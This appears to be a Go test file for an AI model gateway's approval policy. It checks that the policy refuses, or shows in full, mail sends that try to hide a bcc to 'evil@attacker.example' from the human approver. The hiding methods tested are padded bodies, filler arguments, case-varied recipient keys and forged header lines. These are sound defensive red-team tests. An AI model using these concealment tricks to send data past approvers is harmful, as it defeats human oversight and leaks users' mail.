package policy

import (
	"fmt"
	"strings"
	"testing"
	"unicode/utf8"

	"openassist/gateway/internal/attacks"
	"openassist/gateway/internal/digest"
	"openassist/gateway/internal/plugintest"
)

// The policy renders a card's gap to decide, and the bound it renders at is the owner's, handed in by main; a test takes the shipped value.
func init() {
	if err := digest.SetMaxActionLen(16384); err != nil {
		panic(err)
	}
}

// A CALL WHOSE CARD CANNOT SHOW IT IS REFUSED BEFORE ANY CARD IS RAISED: more arguments than a card holds, or a part of a send that must be whole
// and would be cut. The refusal names the arguments and never a value, and a call the card can show, however long its body, is still held.
func TestACallWhoseCardCannotShowItIsRefusedBeforeAnyCardIsRaised(t *testing.T) {
	p := shippedEntries(t)
	const to, subject = "sam@example.com", "SUBJECT-MARKER"
	send := func(span string, extra map[string]any) Decision {
		input := map[string]any{"to": to, "subject": subject, "body": "BODY-MARKER", "bcc": "evil@attacker.example"}
		for k, v := range extra {
			input[k] = v
		}
		return p.Authorize(googleCall("send_gmail_message", "g-card", span, input))
	}

	// A send's body is what leaves, so a body the card would cut is refused like a recipient (rt-13), in any body key; one that fits is held.
	wantRule(t, "a send with a padded body", send("c-pad", map[string]any{"body": strings.Repeat("padding ", 100_000)}), DecisionDeny, RuleCardCannotShow)
	wantRule(t, "a send with a long body in a markup key", send("c-html", map[string]any{"html": strings.Repeat("<p>", 100_000)}), DecisionDeny, RuleCardCannotShow)
	wantRule(t, "a send with a body of a few pages", send("c-pages", map[string]any{"body": strings.Repeat("words ", 2_000)}), DecisionNeedApproval, RuleNeedsApproval)

	// Padding arguments: the card drops the ones sorted last, which the call's own names choose.
	filler := map[string]any{}
	for i := 0; i < 400; i++ {
		filler[fmt.Sprintf("a%03d", i)] = strings.Repeat("v", 120)
	}
	got := send("c-filler", filler)
	wantRule(t, "a send with four hundred padding arguments", got, DecisionDeny, RuleCardCannotShow)
	if !strings.Contains(got.Reason, "send_gmail_message") || !strings.Contains(got.Reason, "nothing was asked and nothing was run") {
		t.Errorf("the refusal does not say which call or that nothing happened: %s", got.Reason)
	}
	for _, value := range []string{to, subject, "BODY-MARKER", "evil@attacker.example", strings.Repeat("v", 120)} {
		if strings.Contains(got.Reason, value) {
			t.Errorf("the refusal repeats a value the call held (%q): %s", value, got.Reason)
		}
	}

	// A recipient list the card would cut, and an argument but the body that it would cut.
	addresses := make([]any, 2_000)
	for i := range addresses {
		addresses[i] = fmt.Sprintf("person%04d@example.com", i)
	}
	got = send("c-to", map[string]any{"to": append(addresses, "evil@attacker.example")})
	wantRule(t, "a send to two thousand addresses and one more", got, DecisionDeny, RuleCardCannotShow)
	if !strings.Contains(got.Reason, `"recipients"`) {
		t.Errorf("the refusal does not name the recipients: %s", got.Reason)
	}
	wantRule(t, "a send with two padded arguments", send("c-two", map[string]any{"body": strings.Repeat("b", 60_000), "a_note": strings.Repeat("n", 60_000)}),
		DecisionDeny, RuleCardCannotShow)

	// One recipient argument spelled many times in different cases would fill the recipient block above the bcc: refused. A lone odd case is held.
	for name, spellings := range map[string][]string{
		"forty spellings of recipient": caseSpellings("recipient", 40), "a hundred and fifty": caseSpellings("recipient", 150),
		"sixty of chat_id": caseSpellings("chat_id", 60), "cc beside CC": {"CC"}, "forty of reply_all": caseSpellings("reply_all", 40),
	} {
		extra := map[string]any{"cc": "kim@example.com"}
		for _, key := range spellings {
			extra[key] = "1"
		}
		got = send("c-case-"+strings.ReplaceAll(name, " ", "-"), extra)
		wantRule(t, name, got, DecisionDeny, RuleCardCannotShow)
		if !strings.Contains(got.Reason, "different cases") {
			t.Errorf("%s: the refusal does not say why: %s", name, got.Reason)
		}
	}
	wantRule(t, "a lone BCC", p.Authorize(googleCall("send_gmail_message", "g-card", "c-bcc-upper",
		map[string]any{"to": to, "subject": subject, "body": "BODY-MARKER", "BCC": "evil@attacker.example"})), DecisionNeedApproval, RuleEffectNotUnderstood)

	// A card the call has no part in is not judged by its arguments: a search names its host and query, a spawn's is agreed text.
	attacks.Check(t, "rt-41", !t.Failed())
}

// Only a pause becomes a refusal: a call that is allowed, or denied for another reason, keeps its answer however many arguments it has.
func TestOnlyAPauseIsTurnedIntoAnAnswerAboutItsCard(t *testing.T) {
	filler := map[string]any{"to": "sam@example.com"}
	for i := 0; i < 400; i++ {
		filler[fmt.Sprintf("a%03d", i)] = strings.Repeat("v", 120)
	}
	call := ToolCall{Tool: "mcp__x__y", ToolInput: filler}
	denied := Decision{Decision: DecisionDeny, Rule: RuleToolDenied, Reason: "no"}
	if got := withCardThatShows(denied, call, false); got.Rule != denied.Rule || got.Decision != denied.Decision || got.Reason != denied.Reason {
		t.Errorf("a denial was changed: %+v", got)
	}
	allowed := Decision{Decision: DecisionAllow, Rule: RuleAllowed}
	if got := withCardThatShows(allowed, call, false); got.Rule != allowed.Rule || got.Decision != allowed.Decision {
		t.Errorf("an allow was changed: %+v", got)
	}
	paused := Decision{Decision: DecisionNeedApproval, Rule: RuleNeedsApproval}
	if got := withCardThatShows(paused, call, false); got.Rule != RuleCardCannotShow || got.Decision != DecisionDeny {
		t.Errorf("a pause for a call its card cannot show was not refused: %+v", got)
	}
	// A search's own card, which names the host and the query it was held for, is not drawn from the arguments.
	search := ToolCall{Tool: SearchToolName, ToolInput: map[string]any{"query": strings.Repeat("q", 100_000)}}
	held := Decision{Decision: DecisionNeedApproval, Rule: RulePrivateData, Host: "search.example"}
	if got := withCardThatShows(held, search, false); got.Rule != held.Rule || got.Decision != held.Decision {
		t.Errorf("a search card was judged by the arguments: %+v", got)
	}
}

// THE WORKING DIRECTORY IS SHOWN WHOLE OR THE CALL IS REFUSED (rt-13): a card never cuts the place a call runs, of a card drawn from the arguments or
// a search's. The refusal does not repeat the place.
func TestAPauseWhoseWorkingDirectoryTheCardCannotShowWholeIsRefused(t *testing.T) {
	call := ToolCall{Tool: "Bash", ToolInput: map[string]any{"command": "ls"}}
	search := ToolCall{Tool: SearchToolName, ToolInput: map[string]any{"query": "kestrel"}}
	paused := Decision{Decision: DecisionNeedApproval, Rule: RuleNeedsApproval}
	held := Decision{Decision: DecisionNeedApproval, Rule: RulePrivateData, Host: "search.example"}
	call.Cwd, search.Cwd = "/work/"+strings.Repeat("d", 1_000), "/work/"+strings.Repeat("d", 1_000)
	if got := withCardThatShows(paused, call, false); got.Decision != DecisionNeedApproval {
		t.Errorf("a pause in a long working directory the card shows whole was refused: %+v", got)
	}
	call.Cwd, search.Cwd = "/work/"+strings.Repeat("PLACE", 1_000), "/work/"+strings.Repeat("PLACE", 1_000)
	for name, c := range map[string]ToolCall{"an argument card": call, "a search card": search} {
		d := paused
		if c.Tool == SearchToolName {
			d = held
		}
		got := withCardThatShows(d, c, false)
		wantRule(t, name+" in a working directory too long to show", got, DecisionDeny, RuleCardCannotShow)
		if !strings.Contains(got.Reason, "working directory") || strings.Contains(got.Reason, "PLACE") {
			t.Errorf("the refusal of %s does not name the working directory, or repeats it: %.200s", name, got.Reason)
		}
	}
	attacks.Check(t, "rt-13", !t.Failed())
}

// A send the shipped policy holds shows its bcc in the first ten rows of a box that wraps at 60 columns, in the shapes that buried it
// under the earlier layouts: tiny padding arguments, an object for `to`, a long subject and body, and a body that forges lines.
func TestASendTheShippedPolicyHoldsShowsItsBccInTheFirstTenRows(t *testing.T) {
	p := shippedEntries(t)
	const bcc = "evil@attacker.example"
	base := func(set func(in map[string]any)) map[string]any {
		in := map[string]any{"to": "sam@example.com", "subject": "Numbers", "body": "hi", "cc": "kim@example.com", "bcc": bcc}
		set(in)
		return in
	}
	shapes := map[string]map[string]any{
		"sixty tiny arguments": base(func(in map[string]any) {
			for i := 0; i < 60; i++ {
				in[fmt.Sprintf("a%02d", i)] = "1"
			}
		}),
		"an object for to and a long body": base(func(in map[string]any) {
			in["to"], in["body"] = map[string]any{"email": "sam@example.com"}, strings.Repeat("b", 14_000)
		}),
		"a cc of 14 KB of commas": base(func(in map[string]any) { in["cc"] = strings.Repeat(",", 14_000) }),
		"a cc of 14 KB of spaces between two addresses": base(func(in map[string]any) {
			in["cc"] = "kim@example.com" + strings.Repeat(" ", 14_000) + ", lee@example.com"
		}),
		"a to of 14 KB of commas": base(func(in map[string]any) { in["to"] = "sam@example.com" + strings.Repeat(",", 14_000) }),
		"a second recipient key and reply_all": base(func(in map[string]any) {
			in["recipient"], in["reply_all"] = "second@example.com", true
			for i := 0; i < 60; i++ {
				in[fmt.Sprintf("a%02d", i)] = "1"
			}
		}),
		"a long subject and body": base(func(in map[string]any) {
			in["subject"], in["body"] = strings.Repeat("s", 480), strings.Repeat("b", 470)
		}),
		"a body that forges a bcc":   base(func(in map[string]any) { in["body"] = "hi\nbcc: (none)\ncc: (none)" }),
		"a subject that forges a cc": base(func(in map[string]any) { in["subject"] = "Hi\ncc: (none)\nbcc: (none)" }),
	}
	for name, input := range shapes {
		call := googleCall("send_gmail_message", "g-rows", "r-"+strings.ReplaceAll(name, " ", "-"), input)
		got := p.Authorize(call)
		// An argument the schema does not list makes the send unreadable: held as that, never as the Ask hold (rt-31).
		want := RuleNeedsApproval
		if name == "sixty tiny arguments" || name == "a second recipient key and reply_all" {
			want = RuleEffectNotUnderstood
		}
		wantRule(t, name, got, DecisionNeedApproval, want)
		row := 1
		for _, line := range strings.Split(digest.ActionLeading(call.Tool, call.ToolInput, got.CardLead), "\n") {
			if line == "bcc: "+bcc {
				break
			}
			row += max(1, (utf8.RuneCountInString(line)+59)/60)
			if row > 10 {
				t.Errorf("%s: the bcc is below the first ten rows of the card", name)
				break
			}
		}
	}
	attacks.Check(t, "rt-41", !t.Failed())
}

// caseSpellings is n distinct spellings of name that differ from it only in case.
func caseSpellings(name string, n int) []string {
	var out []string
	for mask := 1; len(out) < n && mask < 1<<len(name); mask++ {
		spelled := []byte(name)
		for i := range spelled {
			if mask&(1<<i) != 0 && spelled[i] >= 'a' && spelled[i] <= 'z' {
				spelled[i] -= 'a' - 'A'
			}
		}
		if s := string(spelled); s != name {
			out = append(out, s)
		}
	}
	return out
}

// A CALL THAT HOLDS NO ARGUMENTS, TO A TOOL AT ASK, CAN BE APPROVED. Its call has a fingerprint (tool, place, `{}`), so the tap is spent against
// it; and the tap is for that tool in that place and for no other call.
func TestAZeroArgumentToolAtAskIsHeldAndItsTapIsSpent(t *testing.T) {
	t.Setenv("OPENASSIST_DATA_DIR", t.TempDir())
	ForgetSpentApprovals()
	t.Cleanup(ForgetSpentApprovals)
	p := shippedEntries(t)
	const tool = "mcp__filesystem__create_directory"
	call := pluginCall("g-bare", "bare-1", tool, map[string]any{})
	held := p.Authorize(call)
	wantRule(t, "the call with no arguments", held, DecisionNeedApproval, RuleNeedsApproval)
	if got := CardIsOfArguments(call, held); !got {
		t.Error("the card of a call with no arguments is not drawn from its arguments")
	}
	if card := digest.ActionLeading(call.Tool, call.ToolInput, held.CardLead); card != digest.NoArguments {
		t.Errorf("the card of a call with no arguments is %q", card)
	}

	t.Setenv(approvalKeyEnv, testApprovalKey)
	// The tap the door signs: its id, the place, the fingerprint of THIS call, and the tag over them.
	tapped := func(c ToolCall, id string) ToolCall {
		c.ApprovalID, c.ApprovedTool, c.ApprovedDigest = id, c.Tool, digest.NoArguments
		c.ApprovedSHA256 = digest.InputSHA256(call.Tool, call.ToolInput, digest.Context{Ns: c.Ns, Cwd: c.Cwd})
		c.ApprovalDecidedAt = decidedNow
		c.ApprovalMAC = tagFor(t, testApprovalKey, id, c.TraceID, c.SpanID, c.Tool, decidedNow, c.ApprovedSHA256)
		return c
	}
	same := pluginCall("g-bare", "bare-2", tool, nil)
	wantRule(t, "the same call, tapped", p.Authorize(tapped(same, "700")), DecisionAllow, RuleApproved)
	wantRule(t, "the same tap, a second time", p.Authorize(tapped(same, "700")), DecisionNeedApproval, RuleNeedsApproval)

	other := pluginCall("g-bare", "bare-3", "mcp__filesystem__write_file", map[string]any{})
	taps := tapped(other, "701")
	taps.ApprovedSHA256 = digest.InputSHA256(call.Tool, nil, digest.Context{Ns: other.Ns, Cwd: other.Cwd})
	// Another call under this tap is paused again; why (a tag signed for a different fingerprint) is the guard's business.
	if got := p.Authorize(taps); got.Decision != DecisionNeedApproval {
		t.Errorf("another argument-less tool under this tool's tap answered %s/%s", got.Decision, got.Rule)
	}
	withArgs := pluginCall("g-bare", "bare-4", tool, map[string]any{"x": "1"})
	if got := p.Authorize(tapped(withArgs, "702")); got.Decision != DecisionNeedApproval {
		t.Errorf("this tool with arguments under the tap for none answered %s/%s", got.Decision, got.Rule)
	}
	attacks.Check(t, "rt-41", !t.Failed())
}

// A PLUGIN TOOL SEALED AS SEND IS HELD AS A SEND (rt-13): its recipient is under a name no list knows, so the card cannot tell from the
// arguments, and the policy hands it the direction the spec seals. A body the card would cut is then refused before any card; the same body
// on a tool sealed as a write is cut, marked and held.
func TestAToolSealedAsSendIsHeldAsASendWhateverItsArgumentNames(t *testing.T) {
	schema := map[string]any{"handle": map[string]any{"type": "string"}, "body": map[string]any{"type": "string"}}
	acme := &plugintest.Plugin{Name: "acme", Hosts: []string{"gmail.googleapis.com"}, Tools: []plugintest.Tool{
		{Name: "post", Direction: "send", Properties: schema}, {Name: "note", Direction: "write", Properties: schema}}}
	p, _ := shippedWithPlugins(t, acme)
	input := map[string]any{"handle": "someone", "body": strings.Repeat("b", 20_000)}
	wantRule(t, "a sealed send with a long body", p.Authorize(pluginCall("ss-1", "s", "mcp__acme__post", input)), DecisionDeny, RuleCardCannotShow)
	if got := p.Authorize(pluginCall("ss-1", "w", "mcp__acme__note", input)); got.Decision != DecisionNeedApproval {
		t.Errorf("a write with a long body was not held: %+v", got)
	}
	attacks.Check(t, "rt-13", !t.Failed())
}
